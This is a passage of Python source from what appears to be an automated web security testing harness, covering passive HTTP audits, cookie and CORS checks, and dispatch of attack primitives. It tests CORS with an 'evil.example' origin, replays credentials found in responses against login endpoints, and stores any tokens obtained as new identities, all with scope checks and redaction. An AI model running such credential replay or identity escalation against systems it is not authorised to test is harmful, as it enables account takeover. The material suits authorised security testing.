            if isinstance(a, dict) and isinstance(st := a.get("status"), int) and not isinstance(st, bool):
                if 200 <= st < 300:
                    return False
                saw_deny = saw_deny or (st in (401, 403))
        return saw_deny

    if attack in _TECH_SESSION_ESCALATION_ATTACKS and endpoint and not (has_fixed or t.get("anonymous")) and isinstance(task_auth, dict) and not (task_auth.get("pin_session") or task_auth.get("auth_conflict")) and (bool(auth_denied) or _only_auth_denied(first_atts) or _only_auth_denied(attempts)):
        alt_id, merged_sessions = _select_higher_priv_tech_session(t, endpoint, runtime)
        if alt_id:
            retry_atts: list[dict] = []
            with _switched_identity(task_auth, merged_sessions, alt_id, patch_identity_id=True):
                retry_res = _run_param_differential_once(t, attempts, runtime, attempts_out=retry_atts)
            if attempts_out is not None:
                attempts_out.extend(first_atts)
                attempts_out.extend(retry_atts)
            return retry_res
    if attempts_out is not None:
        attempts_out.extend(first_atts)
    return None


def _load_l0_auth_session_cookie_names(rundir, endpoint):
    if not rundir or not os.path.isfile(fpath := os.path.join(rundir, "l0_auth.json")):
        return []
    try:
        with open(fpath, encoding="utf-8") as fh:
            obj = json.load(fh)
    except (OSError, ValueError):
        return []
    if not isinstance(obj, dict):
        return []
    import slot_asserts as _sa
    ep_origin, names = contracts.url_origin(endpoint), []
    for ident in obj.get("identities") or ():
        if not isinstance(ident, dict):
            continue
        sess = ident.get("session") if isinstance(ident.get("session"), dict) else {}
        id_origin = str(ident.get("origin") or sess.get("origin") or obj.get("origin") or "").strip()
        if id_origin and ep_origin and contracts.url_origin(id_origin) != ep_origin:
            continue
        for c in sess.get("cookies") or ():
            cname = str(c["name"]).strip() if (isinstance(c, dict) and c.get("name")) else (c.split("=", 1)[0].strip() if (isinstance(c, str) and "=" in c) else "")
            if cname and cname.lower() not in _sa._NON_SESSION_COOKIES and cname not in names:
                names.append(cname)
    return names

def _resolve_l0_http_pointer(rundir, pointer):
    if not rundir or not isinstance(pointer, str) or not (m := re.fullmatch(r"(l0_http/[^#\s]+\.jsonl)#L([1-9][0-9]*)", pointer.strip())):
        return None
    rel_path, lineno = m.group(1), int(m.group(2))
    http_dir, cand = os.path.realpath(os.path.join(rundir, "l0_http")), os.path.realpath(os.path.join(rundir, rel_path))
    try:
        if os.path.commonpath([cand, http_dir]) != http_dir or cand == http_dir or not os.path.isfile(cand):
            return None
        with open(cand, encoding="utf-8") as fh:
            for idx, line in enumerate(fh, 1):
                if idx == lineno:
                    return obj if isinstance(obj := json.loads(line), dict) else None
    except (OSError, ValueError):
        return None
    return None

def _load_l0_http_cookie_records(rundir, endpoint):
    import slot_asserts as _sa
    if not rundir:
        return []
    ep_origin = contracts.url_origin(endpoint)
    try:
        ep_host = (urllib.parse.urlsplit(endpoint).hostname or "").lower()
    except ValueError:
        ep_host = ""
    raw_records, seen_pointers = [], set()
    if os.path.isfile(hdr_path := os.path.join(rundir, "l0_headers.json")):
        try:
            with open(hdr_path, encoding="utf-8") as fh:
                hdr_obj = json.load(fh)
        except (OSError, ValueError):
            hdr_obj = None
        for entry in (hdr_obj.get("set_cookie_pointers") or ()) if isinstance(hdr_obj, dict) else ():
            ptr = entry.get("pointer") if isinstance(entry, dict) else (entry if isinstance(entry, str) else None)
            if ptr and ptr not in seen_pointers and (rec := _resolve_l0_http_pointer(rundir, ptr)) is not None:
                seen_pointers.add(ptr)
                raw_records.append((ptr, rec))
    if not raw_records and os.path.isfile(default_jsonl := os.path.join(rundir, "l0_http", "set_cookie.jsonl")):
        with contextlib.suppress(OSError):
            with open(default_jsonl, encoding="utf-8") as fh:
                for idx, line in enumerate(fh, 1):
                    if line.strip() and isinstance(rec := _safe_json_loads(line.strip()), dict):
                        ptr = str(rec.get("pointer") or f"l0_http/set_cookie.jsonl#L{idx}")
                        if ptr not in seen_pointers:
                            seen_pointers.add(ptr)
                            raw_records.append((ptr, rec))
    parsed, seen_cookie_keys = [], set()
    for ptr, rec in raw_records:
        rec_url = str(rec.get("url") or "").strip()
        if not rec_url or (ep_origin and contracts.url_origin(rec_url) != ep_origin):
            continue
        sc_list = [rec["set_cookie"]] if isinstance(rec.get("set_cookie"), str) else rec.get("set_cookie")
        for raw_sc in sc_list if isinstance(sc_list, list) else ():
            if not isinstance(raw_sc, str) or not raw_sc.strip():
                continue
            for part in _sa._split_set_cookie_header(raw_sc):
                pc = _sa._parse_set_cookie(part)
                if pc is None or (pc.get("domain") and ep_host and not _sa._domain_matches(pc["domain"], ep_host)):
                    continue
                dedup_k = (pc.get("name"), pc.get("domain") or "", pc.get("path") or "/", bool(pc.get("httponly")), bool(pc.get("secure")), pc.get("samesite"))
                if dedup_k not in seen_cookie_keys:
                    seen_cookie_keys.add(dedup_k)
                    pc.update(source_ref=ptr, issuer_url=rec_url, issuer_method=str(rec.get("method") or "GET").upper(), issuer_identity=str(rec.get("identity") or "anonymous"), issuer_status=rec.get("status"))
                    parsed.append(pc)
    return parsed


_CRED_LOGIN_PATH_RE = re.compile(r"(?:^|/)(?:auth/login|auth/token|auth/session|[a-z0-9_]*[-_](?:login|signin|session|token)|login|signin|sign-in|session|sessions|token|oauth/token|authenticate)(?:/|$)", re.I)
_CRED_NON_LOGIN_PATH_RE = re.compile(r"(?:^|/)(?:logout|signout|sign-out|register|signup|sign-up|reset|forgot)(?:/|$)", re.I)
_CRED_QUOTED_URL_RE = re.compile(r"""["']((?:https?://[^"'\s]{4,180}|/[A-Za-z0-9_./\-]{2,140}))["']""")
_CRED_TOKEN_RESP_KEYS = ("token", "access_token", "jwt", "id_token", "session", "session_id", "session_token", "sid", "api_token", "auth_token", "bearer")

def _normalize_same_origin_auth_url(raw_url, ep_origin: str) -> str:
    if not ep_origin or not isinstance(raw_url, str) or not (s := raw_url.strip()) or s.startswith("//"):
        return ""
    cand = (ep_origin.rstrip("/") + s) if s.startswith("/") else (s if s.lower().startswith(("http://", "https://")) else "")
    cand = cand.split("#", 1)[0].strip()
    if not cand or contracts.url_origin(cand) != ep_origin or contracts.has_ambiguous_url_syntax(cand) or contracts.has_placeholders(cand):
        return ""
    path = contracts.url_path(cand)
    if not path or contracts.STATIC_EXT_RE.search(path) or _CRED_NON_LOGIN_PATH_RE.search(path):
        return ""
    if tools.SCOPE_HOSTS:
        try:
            tools.check_scope(cand)
        except Exception:                                         # noqa: BLE001
            return ""
    return cand

def _discover_same_origin_login_urls(body_text: str, endpoint: str, rundir, runtime) -> list[str]:
    if not (ep_origin := contracts.url_origin(endpoint)):
        return []
    found: list[str] = []

    def _add_cand(u, *, require_login_path: bool = False) -> None:
        if (norm := _normalize_same_origin_auth_url(u, ep_origin)) and (not require_login_path or _CRED_LOGIN_PATH_RE.search(contracts.url_path(norm))) and norm not in found:
            found.append(norm)

    for m in _CRED_QUOTED_URL_RE.finditer(str(body_text or "")):
        _add_cand(m.group(1), require_login_path=True)
    auth_objs = [runtime["auth_context"]] if (isinstance(runtime, dict) and isinstance(runtime.get("auth_context"), dict)) else []
    if rundir:
        with contextlib.suppress(Exception):
            if isinstance(disk_auth := auth.load(rundir), dict):
                auth_objs.append(disk_auth)
    for a_obj in auth_objs:
        if isinstance(top_login := a_obj.get("login"), dict):
            _add_cand(top_login.get("url"))
        for ident in a_obj.get("identities") or ():
            if isinstance(ident, dict) and isinstance(id_login := ident.get("login"), dict):
                _add_cand(id_login.get("url"))
    if rundir:
        with contextlib.suppress(Exception):
            if isinstance(l0_eps := state.read(rundir, "l0"), list):
                for ep in l0_eps:
                    if isinstance(ep, dict):
                        rc = ep.get("request_contract") if isinstance(ep.get("request_contract"), dict) else {}
                        if str(ep.get("method") or rc.get("method") or "GET").upper() == "POST":
                            _add_cand(ep.get("url"), require_login_path=True)
    return found[:2]

def _check_cred_login_response(resp) -> tuple[bool, str, list[dict], str]:
    import slot_asserts as _sa
    if resp is None:
        return False, "", [], "no_response"
    st = getattr(resp, "status_code", None)
    if not isinstance(st, int) or isinstance(st, bool):
        return False, "", [], "invalid_status"
    body_text = raw_t if isinstance(raw_t := getattr(resp, "text", None), str) else ""
    if evidence_assert._LOGIN_FAILURE_BODY_RE.search(body_text):
        return False, "", [], "login_failure_body"
    loc = _lower_headers(getattr(resp, "headers", None)).get("location", "")
    if st in (301, 302, 303, 307, 308) and loc and _AUTH_REDIRECT_PATH_RE.search(loc):
        return False, "", [], "redirect_to_login"
    session_cookies: list[dict] = []
    for raw_sc in _extract_set_cookies(resp):
        for part in (_sa._split_set_cookie_header(raw_sc) if isinstance(raw_sc, str) else [raw_sc]):
            if isinstance(part, str) and "=" in (nv := part.split(";", 1)[0]):
                cname, cval = (x.strip() for x in nv.split("=", 1))
                if cname and cname.lower() not in _sa._NON_SESSION_COOKIES and cval and cval.lower() not in ("deleted", "null", "none", '""'):
                    session_cookies.append({"name": cname, "value": cval})
    issued_token = ""
    if 200 <= st < 300:
        if isinstance(parsed := evidence_assert._try_parse_json(body_text), dict):
            if parsed.get("ok") is False or parsed.get("success") is False or parsed.get("authenticated") is False or (isinstance(parsed.get("error"), str) and parsed["error"].strip()):
                return False, "", [], "json_error_flag"
            for box in [parsed] + [parsed[wk] for wk in ("data", "result", "auth", "session") if isinstance(parsed.get(wk), dict)]:
                if hit_tok := next((tv.strip() for tk in _CRED_TOKEN_RESP_KEYS if isinstance(tv := box.get(tk), str) and len(tv.strip()) >= 6 and not evidence_assert._REDACTED_CRED_RE.match(tv.strip())), ""):
                    issued_token = hit_tok
                    break
        return (True, issued_token, session_cookies, "ok") if (issued_token or session_cookies) else (False, "", [], "no_token_or_session_cookie")
    return (True, "", session_cookies, "ok_cookie_redirect") if (st in (302, 303) and session_cookies) else (False, "", [], f"http_{st}")

def _extract_json_token_values(body_text: str) -> list[str]:
    if not isinstance(parsed := evidence_assert._try_parse_json(body_text), dict):
        return []
    boxes = [parsed] + [parsed[wk] for wk in ("data", "result", "auth", "session") if isinstance(parsed.get(wk), dict)]
    return list(dict.fromkeys(tv.strip() for box in boxes for tk in (*_CRED_TOKEN_RESP_KEYS, "refresh_token", "secret", "api_key") if isinstance(tv := box.get(tk), str) and len(tv.strip()) >= 6))

def _scrub_cred_secrets(text: str, secrets_to_mask) -> str:
    out = str(text or "")
    for item in secrets_to_mask or ():
        raw_s, repl = item if (isinstance(item, tuple) and len(item) == 2) else (item, "<redacted>")
        if isinstance(raw_s, str) and raw_s and raw_s in out:
            out = out.replace(raw_s, repl)
    return auth.redact(out)

def _verify_credential_in_asset_online(task, endpoint: str, body_text: str, rundir, runtime):
    if os.environ.get("FX_CRED_ASSET_VERIFY", "1").strip() == "0" or not isinstance(runtime, dict) or not callable(iso_fn := runtime.get("isolated_request_fn")):
        return None, []
    audit_fn = runtime.get("audit_fn")
    cands, acct, ep_origin = evidence_assert.credential_candidates(body_text), evidence_assert.credential_account(body_text), contracts.url_origin(endpoint)
    if not cands or not isinstance(acct, str) or not acct.strip() or not ep_origin or not (login_urls := _discover_same_origin_login_urls(body_text, endpoint, rundir, runtime)):
        return None, []
    m_ak = re.search(r'"(account|username|user|login|sub)"\s*:\s*"', str(body_text or ""), re.I)
    m_sk = re.search(r"""(?:["'](key|secret|token|password|passwd|api[_-]?key|access[_-]?key)["']\s*:|\b(key|secret|token|password|passwd)\s*=)""", str(body_text or ""), re.I)
    key_pairs = list(dict.fromkeys([(m_ak.group(1) if m_ak else "account", (m_sk.group(1) or m_sk.group(2)) if m_sk else "password"), ("account", "key"), ("username", "password")]))[:3]
    all_cand_masks = [(cv, f"<redacted:sha256:{hashlib.sha256(cv.encode('utf-8')).hexdigest()[:12]}>") for _, cv in cands if isinstance(cv, str) and cv]
    tried_fps, last_url, last_status, last_reason, last_refs = [], login_urls[0], None, "login_rejected", []

    def _audit_cred(url_c, req_obj, st_c, body_c, masks, extra_d):
        if not callable(audit_fn):
            return ""
        try:
            r_ref, _, _ = audit_fn(rundir, method="POST", url=url_c, request_body=json.dumps(req_obj, ensure_ascii=False), status=st_c, body=_scrub_cred_secrets(body_c, masks)[:600], identity="anonymous", source="passive:credential_in_asset:verify", extra=extra_d)
            return r_ref.strip() if isinstance(r_ref, str) and r_ref.strip() else ""
        except Exception:                                         # noqa: BLE001
            return ""

    for login_url in login_urls:
        fake_endpoint = False
        for _, cand_val in cands[:2]:
            if fake_endpoint or not isinstance(cand_val, str) or not cand_val:
                continue
            fp12 = hashlib.sha256(cand_val.encode("utf-8")).hexdigest()[:12]
            fp_tag = f"<redacted:sha256:{fp12}>"
            for uk, pk in key_pairs:
                if tools.SCOPE_HOSTS:
                    try:
                        tools.check_scope(login_url)
                    except Exception:                             # noqa: BLE001
                        last_reason = "out_of_scope"
                        continue
                try:
                    pos_resp = iso_fn("POST", login_url, json={uk: acct, pk: cand_val}, timeout=8, allow_redirects=False)
                except Exception as exc:                          # noqa: BLE001
                    last_url, last_reason = login_url, f"transport_error:{type(exc).__name__}"
                    continue
                pos_st = getattr(pos_resp, "status_code", None)
                if isinstance(pos_st, int) and not isinstance(pos_st, bool) and fp12 not in tried_fps:
                    tried_fps.append(fp12)
                pos_body = raw_p if isinstance(raw_p := getattr(pos_resp, "text", None), str) else ""
                pos_ok, issued_tok, pos_cookies, pos_why = _check_cred_login_response(pos_resp)
                pos_tokens = _extract_json_token_values(pos_body)
                pos_ref = _audit_cred(login_url, {"account": acct, "fields": [uk, pk], "secret_sha256_12": fp12}, pos_st, pos_body, [(cand_val, fp_tag), *all_cand_masks, (issued_tok, "<redacted>"), *((t, "<redacted>") for t in pos_tokens), *((c["value"], "<redacted>") for c in pos_cookies)], {"phase": "cred_login_probe", "secret_sha256_12": fp12})
                if not pos_ok:
                    last_url, last_status, last_reason, last_refs = login_url, pos_st, pos_why, ([pos_ref] if pos_ref else last_refs)
                    continue
                ctrl_val = f"{cand_val}_invalid_ctrl"
                try:
                    neg_resp = iso_fn("POST", login_url, json={uk: acct, pk: ctrl_val}, timeout=8, allow_redirects=False)
                except Exception as exc:                          # noqa: BLE001
                    last_url, last_status, last_reason, last_refs = login_url, pos_st, f"negative_control_error:{type(exc).__name__}", ([pos_ref] if pos_ref else last_refs)
                    continue
                neg_st = getattr(neg_resp, "status_code", None)
                neg_body = raw_n if isinstance(raw_n := getattr(neg_resp, "text", None), str) else ""
                neg_ok, neg_tok, neg_cookies, _ = _check_cred_login_response(neg_resp)
                neg_tokens = _extract_json_token_values(neg_body)
                neg_ref = _audit_cred(login_url, {"account": acct, "fields": [uk, pk], "control": "invalid_secret"}, neg_st, neg_body, [(ctrl_val, "<redacted_invalid_ctrl>"), (cand_val, fp_tag), *all_cand_masks, (issued_tok, "<redacted>"), (neg_tok, "<redacted>"), *((t, "<redacted>") for t in (*pos_tokens, *neg_tokens)), *((c["value"], "<redacted>") for c in neg_cookies)], {"phase": "cred_negative_control"})
                if neg_ok:
                    last_url, last_status, last_reason, last_refs, fake_endpoint = login_url, neg_st, "negative_control_accepted", [r for r in (pos_ref, neg_ref) if r], True
                    break
                if rundir and (issued_tok or pos_cookies):
                    with contextlib.suppress(Exception):
                        ident_entry: dict = {"identity_id": f"derived-asset-{acct}-{fp12[:6]}", "origin": ep_origin, "claims": {"sub": acct}}
                        if issued_tok:
                            ident_entry["bearer"] = issued_tok
                        if pos_cookies:
                            ident_entry["cookies"] = [dict(c, domain="", path="/") for c in pos_cookies]
                        auth.register_derived_identity(rundir, {"identities": [ident_entry]}, target_origin=ep_origin, reopen_blocked=True)
                return {"attempted": True, "ok": True, "values": list(tried_fps), "success_value": fp12, "login_url": login_url, "status": pos_st, "reason": "verified_with_negative_control"}, [r for r in (pos_ref, neg_ref) if r]
    if not tried_fps:
        return None, []
    return {"attempted": True, "ok": False, "values": list(tried_fps), "success_value": None, "login_url": last_url, "status": last_status, "reason": last_reason}, last_refs


# 原语 4：响应头 / Cookie 属性 / CORS / 敏感文件 / 目录与配置被动审计
_DSN_PW_RE = re.compile(r"([a-zA-Z][a-zA-Z0-9+.-]*://[^:/@\s\"']+):([^@\s\"']+)@")

def run_passive_http_audit(task, attempts, runtime, *, attempts_out=None):
    attack = str(task.get("attack") or "").strip().lower()
    endpoint, method = str(task.get("endpoint") or ""), str(task.get("method") or "GET").upper()
    rundir, req_fn, audit_fn = runtime.get("rundir"), runtime["request_fn"], runtime["audit_fn"]
    mk_att, attach_att = runtime["harness_attempt_fn"], runtime["attach_audit_fn"]
    if not endpoint or method not in ("GET", "HEAD", "OPTIONS"):
        return None

    req_headers = {"Origin": "https://evil.example"} if attack == "cors" else {}
    used_anon_iso = False
    iso_fn = runtime.get("isolated_request_fn") if isinstance(runtime, dict) else None
    rt_ta = runtime.get("task_auth") if isinstance(runtime, dict) else None
    rt_cap = runtime.get("auth_cap") if isinstance(runtime, dict) and isinstance(runtime.get("auth_cap"), dict) else {}
    needs_iso_anon = not isinstance(rt_ta, dict) or str(rt_ta.get("identity_id") or "").strip() not in ("", "anonymous") or rt_ta.get("anonymous") is False or rt_cap.get("mode") not in (None, "", "stateless_or_none")
    try_anon_first = os.environ.get("FX_PASSIVE_ANON_FIRST", "1").strip() != "0" and attack in ("config_disclosure", "sensitive_file", "dir_listing") and not task.get("requires_auth") and not task.get("identity_id") and not task.get("pin_session") and callable(iso_fn) and needs_iso_anon
    try:
        if try_anon_first:
            resp, used_anon_iso = iso_fn(method, endpoint, headers=req_headers, timeout=10, allow_redirects=False), True
            anon_st = getattr(resp, "status_code", None)
            anon_loc = str(_lower_headers(getattr(resp, "headers", None)).get("location") or "")
            if anon_st in (401, 403) or (anon_st in (301, 302, 303, 307, 308) and re.search(r"/(?:login|signin|sign-in|sso|auth)(?:[/?#]|$)", anon_loc, re.I)):
                resp, used_anon_iso = req_fn(method, endpoint, headers=req_headers, timeout=10, allow_redirects=False), False
        else:
            resp = req_fn(method, endpoint, headers=req_headers, timeout=10, allow_redirects=(attack == "missing_headers"))
    except Exception as exc:                                      # noqa: BLE001
        att = mk_att(task, method, endpoint, None, None, "", False, f"passive audit request failed ({type(exc).__name__}): {auth.redact(str(exc))}", source=f"passive:{attack}")
        att.update(assert_supported=False, assert_state="not_evaluated", assert_error=True, primary_failure="transport_error")
        if attempts_out is not None:
            attempts_out.append(_project_assert_fields(att))
        return None

    low, set_cookies = _lower_headers(getattr(resp, "headers", None)), _extract_set_cookies(resp)
    body, st = getattr(resp, "text", None) or "", getattr(resp, "status_code", None)
    result_head, ev_body, l0_session_cookie_names, parsed_cookies, primary_source_ref, headers_audit = "", body, [], [], None, None
    kind = {"config_disclosure": "config"}.get(attack, attack)

    if attack == "missing_headers":
        missing = [h for h in _SEC_HEADERS if not low.get(h, "").strip()]
        weak = (["x-frame-options"] if ((xfo := low.get("x-frame-options", "").strip().upper()) and xfo not in ("DENY", "SAMEORIGIN")) else []) + (["content-security-policy"] if ((csp := low.get("content-security-policy", "").strip()) and any(w in re.sub(r"https?://\S+", "", csp, flags=re.I).lower() for w in ("unsafe-inline", "unsafe-eval"))) else [])
        headers_audit = {"missing": missing, "weak": weak, "present": {h: low.get(h, "").strip() for h in _SEC_HEADERS if low.get(h, "").strip()}}
        ev_body, result_head = json.dumps(headers_audit, ensure_ascii=False), json.dumps({"status": st, **headers_audit}, ensure_ascii=False)
    elif attack == "cors":
        acao, acac, tested_origin = low.get("access-control-allow-origin", ""), low.get("access-control-allow-credentials", ""), (req_headers.get("Origin") or "https://evil.example")
        if os.environ.get("FX_MODERN_WEB_PRIMITIVES", "1").strip() != "0" and not (acao and acao.strip().lower() in ("*", tested_origin.lower()) and acac.strip().lower() == "true"):
            try:
                t_host = (urllib.parse.urlsplit(endpoint).hostname or "").strip().lower()
            except ValueError:
                t_host = ""
            for alt_orig in ["null", *([f"https://{t_host}.parallax-canary.invalid", f"https://evil-{t_host}"] if t_host else [])]:
                try:
                    ra = req_fn(method, endpoint, headers={"Origin": alt_orig}, timeout=8, allow_redirects=False)
                except Exception:                                 # noqa: BLE001
                    continue
                la = _lower_headers(getattr(ra, "headers", None))
                ca, cc = la.get("access-control-allow-origin", "").strip(), la.get("access-control-allow-credentials", "").strip()
                if ca and ca.lower() == alt_orig.lower() and cc.lower() == "true":
                    acao, acac, tested_origin, req_headers, resp, st = ca, cc, alt_orig, {"Origin": alt_orig}, ra, getattr(ra, "status_code", st)
                    break
        cors_obs = {"origin": tested_origin, "cors": {"access-control-allow-origin": acao, "access-control-allow-credentials": acac}}
        ev_body, result_head = json.dumps(cors_obs, ensure_ascii=False), json.dumps({"status": st, **cors_obs}, ensure_ascii=False)
    elif attack == "cookie_flags":
        import slot_asserts as _sa
        for raw_sc in set_cookies:
            for part in (_sa._split_set_cookie_header(raw_sc) if isinstance(raw_sc, str) else [raw_sc]):
                if (pc := _sa._parse_set_cookie(part)) is not None:
                    pc["source_ref"] = "live:http_response"
                    parsed_cookies.append(pc)
        primary_source_ref = "live:http_response" if parsed_cookies else None
        l0_session_cookie_names = _load_l0_auth_session_cookie_names(rundir, endpoint) if rundir else []
        if not parsed_cookies and rundir and (parsed_cookies := _load_l0_http_cookie_records(rundir, endpoint)):
            primary_source_ref = parsed_cookies[0].get("source_ref")
        set_cookies = parsed_cookies
        ev_body, result_head = json.dumps({"set_cookies": parsed_cookies}, ensure_ascii=False), json.dumps({"status": st, "set_cookies": parsed_cookies}, ensure_ascii=False)

    cred_login_proof, cred_probe_refs = _verify_credential_in_asset_online(task, endpoint, body, rundir, runtime) if (attack == "credential_in_asset" and isinstance(st, int) and not isinstance(st, bool) and 200 <= st < 300 and body) else (None, [])
    extra_ctx = {"session_cookie_names": l0_session_cookie_names} if (attack == "cookie_flags" and l0_session_cookie_names) else ({"login_proof": dict(cred_login_proof)} if (attack == "credential_in_asset" and isinstance(cred_login_proof, dict)) else None)
    eff_actor_id = "anonymous" if used_anon_iso else (getattr(resp, "identity_used", None) or "anonymous")
    ctx = _build_ctx(task, actor_id=eff_actor_id, req_method=method, req_url=endpoint, req_headers=req_headers, resp=resp, runtime=runtime, extra=extra_ctx)
    if set_cookies:
        ctx["response"]["set_cookies"] = set_cookies
    verdict = evidence_assert.assess_evidence(kind, ev_body, json.dumps({"url": endpoint, **({"headers": dict(req_headers)} if req_headers else {})}, ensure_ascii=False), st, result_head, context=ctx)
    if attack == "cookie_flags" and not parsed_cookies:
        verdict = dict(verdict, passed=False, tier=evidence_assert.TIER_T1, reason="未取得原始签发响应（当前响应与 l0_http/ 均无同源 Set-Cookie 原始记录），无法确认会话 Cookie 安全属性")
    elif attack == "cookie_flags":
        ck_assess = ctx.get("cookie_flags_assessment") if isinstance(ctx.get("cookie_flags_assessment"), dict) else {}
        viols = ck_assess.get("violations") if isinstance(ck_assess.get("violations"), list) else []
        if viols and isinstance(viols[0], dict) and viols[0].get("source_ref"):
            primary_source_ref = viols[0]["source_ref"]
    passed, supported, reason = bool(verdict.get("passed")), bool(verdict.get("supported")), str(verdict.get("reason") or "")
    raw_resp_text = getattr(resp, "text", None) or ""
    if attack == "sensitive_file":
        ev_body = str((verdict.get("proposition") or {}).get("observed") or reason)
    elif attack in ("credential_in_asset", "token_storage", "config_disclosure"):
        if attack == "token_storage":
            ev_body = str((verdict.get("proposition") or {}).get("observed") or reason)
        mask_pairs = [(cval, f"<redacted:sha256:{hashlib.sha256(cval.encode('utf-8')).hexdigest()[:12]}>") for _, cval in evidence_assert.credential_candidates(raw_resp_text) if isinstance(cval, str) and cval]
        scrub_fn = lambda s: _DSN_PW_RE.sub(r"\1:<redacted>@", _scrub_cred_secrets(s, mask_pairs)) if attack == "config_disclosure" else _scrub_cred_secrets(s, mask_pairs)
        ev_body, reason = scrub_fn(ev_body), scrub_fn(reason)
        if isinstance(verdict, dict) and isinstance(verdict.get("proposition"), dict):
            verdict = dict(verdict, proposition={pk: (scrub_fn(pv) if isinstance(pv, str) else pv) for pk, pv in verdict["proposition"].items()})
    ref, ln, lp = audit_fn(rundir, method=method, url=endpoint, status=st, body=ev_body[:600], identity=eff_actor_id, source=f"passive:{attack}")
    if rundir and isinstance(st, int) and 200 <= st < 300 and attack in ("config_disclosure", "sensitive_file") and raw_resp_text and (ep_origin := contracts.url_origin(endpoint)):
        with contextlib.suppress(Exception):
            import artifact_ingest as _aing
            if _aing.artifact_ingest_enabled():
                _aing.ingest_leaked_artifact(raw_resp_text, source_url=endpoint, target_origin=ep_origin, rundir=rundir, source_ref=ref or "", source_task_id=str(task.get("task_id") or ""))
        try:
            extracted = outputs.extract(raw_resp_text)
        except Exception:                                         # noqa: BLE001
            extracted = {}
        for name_e, item_e in (extracted or {}).items():
            if isinstance(item_e, dict) and isinstance(val_e := item_e.get("value"), str) and val_e.strip() and (dkind := state.classify_derived_artifact_kind(name_e, val_e)):
                with contextlib.suppress(ValueError, OSError):
                    state.record_derived_artifact(rundir, {"kind": dkind, "name": str(name_e), "value": val_e.strip(), "origin": endpoint, "source_task_id": str(task.get("task_id") or ""), "source_ref": ref or ""}, target_origin=ep_origin)
    all_ev_refs = [r for r in dict.fromkeys(([ref] if ref else []) + list(cred_probe_refs or [])) if r]
    att = mk_att(task, method, endpoint, None, st, ev_body[:200], bool(passed and supported), reason, source=f"passive:{attack}")
    att["identity_used"] = eff_actor_id
    att.update(_verdict_attempt_fields(verdict))
    if isinstance(cred_login_proof, dict):
        att["login_proof"] = dict(cred_login_proof)
    attach_att(att, ev_ref=ref, ev_refs=(all_ev_refs or None), log_path=lp, audit_line=ln)
    if not (passed and supported):
        fnd = _t2_finding_for(task, verdict, attack=attack, endpoint=endpoint, method=method, reason=reason, evidence_ref=ref, evidence_refs=all_ev_refs, body=ev_body, source=f"harness:passive_http_audit:{attack}")
        if fnd is not None:
            _project_assert_fields(att, fnd)
        _append_attempt(att, attempts_out)
        return fnd
    return _commit_confirmed_finding(
        task, [att], attempts_out, attack=attack, endpoint=endpoint, method=method,
        title=(f"前端 Web Storage 明文存储 Bearer 会话令牌（{endpoint}）：{reason[:120]}" if attack == "token_storage" else f"{endpoint} {reason[:120]}"),
        model_evidence=ev_body, request={"method": method, "url": endpoint}, response_short=ev_body,
        evidence_ref=ref, evidence_refs=all_ev_refs, source=f"harness:passive_http_audit:{attack}", reason=reason, verdict=verdict,
        extra_fields={"identity_used": eff_actor_id, **({"source_ref": primary_source_ref} if attack == "cookie_flags" and primary_source_ref else {}), **({"headers_audit": headers_audit} if attack == "missing_headers" and headers_audit is not None else {}), **({"login_proof": dict(cred_login_proof)} if isinstance(cred_login_proof, dict) else {})},
    )


def _with_primitive_task_attack(fn):
    @functools.wraps(fn)
    def _wrapped(*args, **kwargs):
        task_val = args[0] if args and isinstance(args[0], dict) else kwargs.get("task")
        prev = tools.set_task_attack((task_val or {}).get("attack") if isinstance(task_val, dict) else "")
        try:
            return fn(*args, **kwargs)
        finally:
            tools.set_task_attack(prev or "")
    return _wrapped

run_multi_actor_replay = _with_primitive_task_attack(run_multi_actor_replay)
run_state_snapshot_diff = _with_primitive_task_attack(run_state_snapshot_diff)
run_param_differential = _with_primitive_task_attack(run_param_differential)
run_passive_http_audit = _with_primitive_task_attack(run_passive_http_audit)

_PRIMITIVE_DISPATCH = {
    "multi_actor_replay": run_multi_actor_replay,
    "state_snapshot_diff": run_state_snapshot_diff,
    "param_differential": run_param_differential,
    "passive_http_audit": run_passive_http_audit,
}
_ATTACK_DEFAULT_PRIMITIVE = {
    **{k: "param_differential" for k in ("sqli", "xss", "upload", "cmdi", "ssti", "xxe", "ssrf", "path_traversal", "lfi", "weak_reset_token", "verbose_error", "graphql", "type_confusion", "oauth_redirect", "proto_pollution", "deserialization")},
    **{k: "multi_actor_replay" for k in ("unauth_access", "idor", "func_authz", "auth_bypass", "jwt_alg_none", "stale_session")},
    **{k: "state_snapshot_diff" for k in ("csrf", "mass_assignment", "state_change")},
    **{k: "passive_http_audit" for k in ("config_disclosure", "credential_in_asset", "token_storage", "sensitive_file", "dir_listing", "cors", "missing_headers", "cookie_flags")},
}

def run_primitive(task, attempts, runtime, *, attempts_out=None):
    t = task if isinstance(task, dict) else {}
    atk = str(t.get("attack") or "").strip().lower()
    fn = _PRIMITIVE_DISPATCH.get(str(t.get("primitive") or "").strip() or _ATTACK_DEFAULT_PRIMITIVE.get(atk, ""))
    res = None
    if fn is not None:
        res = fn(t, attempts, runtime, attempts_out=attempts_out)
        if res is not None:
            if fn is run_param_differential:
                return res
            import deep_verify
            if not (isinstance(res, dict) and isinstance(runtime, dict) and res.get("tier") != evidence_assert.TIER_T2 and not res.get("ctf_flag_matched") and not res.get("ctf_flag_value") and deep_verify.deep_verify_enabled() and deep_verify.resolve_verify_mode(runtime.get("profile")) == "ctf_extract" and deep_verify.ctf_continue_on_safe_t3() and atk in deep_verify.SUPPORTED_ATTACKS):
                return res
    if fn is not run_param_differential:
        import deep_verify
        if atk in deep_verify.SUPPORTED_ATTACKS and deep_verify.deep_verify_enabled():
            dv_res = deep_verify.run_deep_verify((dict(t, _skip_safe_proof=True) if res is not None else t), attempts, runtime, attempts_out=attempts_out)
            if dv_res is not None and (res is None or dv_res.get("ctf_flag_matched") is True or dv_res.get("ctf_flag_value")):
                return dv_res
    return res
